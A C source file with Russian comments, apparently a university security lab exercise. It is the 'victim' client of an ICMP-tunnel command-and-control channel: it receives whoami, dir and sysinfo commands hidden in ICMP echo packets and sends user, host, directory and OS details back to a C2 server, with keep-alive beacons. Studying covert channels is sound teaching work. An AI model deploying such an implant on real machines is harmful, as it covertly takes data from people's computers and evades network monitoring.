/* BSIT. Лабораторная работа 3. Вариант 2 - ICMP-туннель.
 * Клиентская программа (ВМ №1, компьютер жертвы).
 *
 * Роль в туннеле: инкапсулирует результаты команд в ICMP Echo Request,
 * отправляет их C2-серверу, получает команды в ICMP Echo Reply.
 *
 * Команды, выполняемые по указанию C2:
 *   whoami   - имя текущего пользователя (GetUserName)
 *   dir      - содержимое каталога (FindFirstFile/FindNextFile)
 *   sysinfo  - имя компьютера, версия ОС (команда по выбору, из опыта лаб.1)
 *
 * Запуск (от администратора - для raw-сокета):
 *   tunnel_client.exe <IP C2-сервера> [id сессии]
 */
#include "common.h"

#ifdef _WIN32
#else
#  include <dirent.h>
#endif
/* выполнить команду и вернуть результат в buf (длина < TUN_MSG_MAX) */
static int exec_command(const char *cmd, const char *arg,
                        char *out, int outmax)
{
    out[0] = 0;

    if (strcmp(cmd, "whoami") == 0) {
#ifdef _WIN32
        char user[256], dom[256];
        DWORD usz = sizeof user, dsz = sizeof dom;
        if (GetUserNameA(user, &usz)) {
            if (GetComputerNameA(dom, &dsz))
                snprintf(out, outmax, "%s\\%s", dom, user);
            else
                snprintf(out, outmax, "%s", user);
        } else {
            snprintf(out, outmax, "whoami: ошибка %lu", (unsigned long)GetLastError());
        }
#else
        const char *u = getenv("USER");
        char host[256];
        if (gethostname(host, sizeof host) != 0)
            host[0] = 0;
        snprintf(out, outmax, "%s\\%s", host, u ? u : "?");
#endif
        return 0;
    }

    if (strcmp(cmd, "dir") == 0) {
        const char *path = arg && arg[0] ? arg : ".";
#ifdef _WIN32
        char pattern[MAX_PATH + 4];
        WIN32_FIND_DATAA fd;
        HANDLE h;
        ULARGE_INTEGER free_nb;
        snprintf(pattern, sizeof pattern, "%s\\*", path);
        h = FindFirstFileA(pattern, &fd);
        if (h == INVALID_HANDLE_VALUE) {
            snprintf(out, outmax, "dir: не удалось открыть каталог %s (ошибка %lu)",
                     path, (unsigned long)GetLastError());
            return 0;
        }
        snprintf(out, outmax, "Содержимое %s:\r\n", path);
        do {
            const char *name = fd.cFileName;
            char line[300];
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
                snprintf(line, sizeof line, "  <DIR>  %s\r\n", name);
            else {
                unsigned long long sz =
                    ((unsigned long long)fd.nFileSizeHigh << 32) |
                    fd.nFileSizeLow;
                snprintf(line, sizeof line, "  %10llu  %s\r\n", sz, name);
            }
            if (strlen(out) + strlen(line) < (size_t)outmax - 1)
                strcat(out, line);
        } while (FindNextFileA(h, &fd));
        FindClose(h);
        if (GetDiskFreeSpaceExA(path, &free_nb, NULL, NULL))
            snprintf(out + strlen(out), outmax - strlen(out),
                     "Свободно: %llu байт\r\n",
                     (unsigned long long)free_nb.QuadPart);
#else
        DIR *d = opendir(path);
        struct dirent *e;
        if (!d) {
            snprintf(out, outmax, "dir: не удалось открыть каталог %s", path);
            return 0;
        }
        snprintf(out, outmax, "Содержимое %s:\n", path);
        while ((e = readdir(d)) != NULL) {
            char line[300];
            snprintf(line, sizeof line, "  %s\n", e->d_name);
            if (strlen(out) + strlen(line) < (size_t)outmax - 1)
                strcat(out, line);
        }
        closedir(d);
#endif
        return 0;
    }

    if (strcmp(cmd, "sysinfo") == 0) {
#ifdef _WIN32
        char comp[MAX_COMPUTERNAME_LENGTH + 1];
        DWORD csz = sizeof comp;
        OSVERSIONINFOA vi;
        vi.dwOSVersionInfoSize = sizeof vi;
        GetVersionExA(&vi);
        GetComputerNameA(comp, &csz);
        snprintf(out, outmax,
                 "Компьютер: %s\r\nОС: Windows %lu.%lu (build %lu)\r\n",
                 comp, vi.dwMajorVersion, vi.dwMinorVersion, vi.dwBuildNumber);
#else
        char comp[256];
        if (gethostname(comp, sizeof comp) != 0)
            comp[0] = 0;
        snprintf(out, outmax, "Компьютер: %s\r\nОС: Linux\r\n", comp);
#endif
        return 0;
    }

    snprintf(out, outmax, "неизвестная команда: %.100s", cmd);
    return 0;
}

int main(int argc, char **argv)
{
    const char *c2_str;
    uint32_t c2_ip;
    uint16_t session;
    SOCK_T s;
    tun_ep ep;
    char req[TUN_MSG_MAX], resp[TUN_MSG_MAX];

    if (argc < 2) {
        fprintf(stderr,
                "Использование: %s <IP C2-сервера> [id сессии]\n"
                "Пример: %s 192.168.56.20 1\n",
                argv[0], argv[0]);
        return 1;
    }
    c2_str = argv[1];
    session = (uint16_t)(argc > 2 ? atoi(argv[2]) : 1);
    if (session == 0)
        session = 1;

    c2_ip = ip_from_string(c2_str);
    if (!c2_ip) {
        fprintf(stderr, "Неверный IP-адрес: %s\n", c2_str);
        return 1;
    }

    if (sock_init() != 0) {
        fprintf(stderr, "Не удалось инициализировать Winsock\n");
        return 1;
    }

    s = raw_icmp_socket();
    if (s == SOCK_INVALID) {
        fprintf(stderr,
                "Не удалось создать raw-socket (ошибка %d).\n"
                "Запустите программу от имени администратора.\n",
                LAST_ERR);
        return 1;
    }

    ep_init(&ep, s, c2_ip, session, 1);

    printf("ICMP-туннель: клиент (жертва). C2 = %s, сессия %u\n",
           c2_str, session);
    printf("Ожидание команд от C2... (Ctrl+C - выход)\n");

    /* главный цикл: ждём команду от C2, выполняем, отправляем результат */
    for (;;) {
        int n = ep_recv_msg(&ep, req, sizeof req - 1, 15000);
        if (n == -2) {
            printf("C2 закрыл сеанс.\n");
            break;
        }
        if (n <= 0) {
            /* таймаут ожидания - HELLO, чтобы C2 видел, что мы живы */
            uint8_t hello[TUN_HDR_LEN];
            tun_pack(hello, TUN_TYPE_HELLO, ep.tx_dir, ep.session, 0, 0);
            icmp_send_echo(s, c2_ip, ep.my_type, ep.icmp_id, 0x1111,
                           hello, TUN_HDR_LEN);
            continue;
        }
        req[n] = 0;
        {
            char *arg = strchr(req, ' ');
            if (arg) *arg++ = 0;
            /* лимит с учётом 16-байтового заголовка туннеля: ep_send_msg
             * принимает не более TUN_MSG_MAX - TUN_HDR_LEN, иначе молча
             * отклоняет сообщение (большой dir не отправлялся вовсе) */
            exec_command(req, arg, resp, sizeof resp - TUN_HDR_LEN);
        }
        printf("Выполнена команда: %s\n", req);
        if (ep_send_msg(&ep, resp, (int)strlen(resp)) != 0) {
            if (ep.peer_closed) {
                printf("C2 закрыл сеанс.\n");
                break;
            }
            fprintf(stderr, "C2 не отвечает, результат не доставлен.\n");
        }
    }

    sock_close(s);
    sock_done();
    return 0;
}
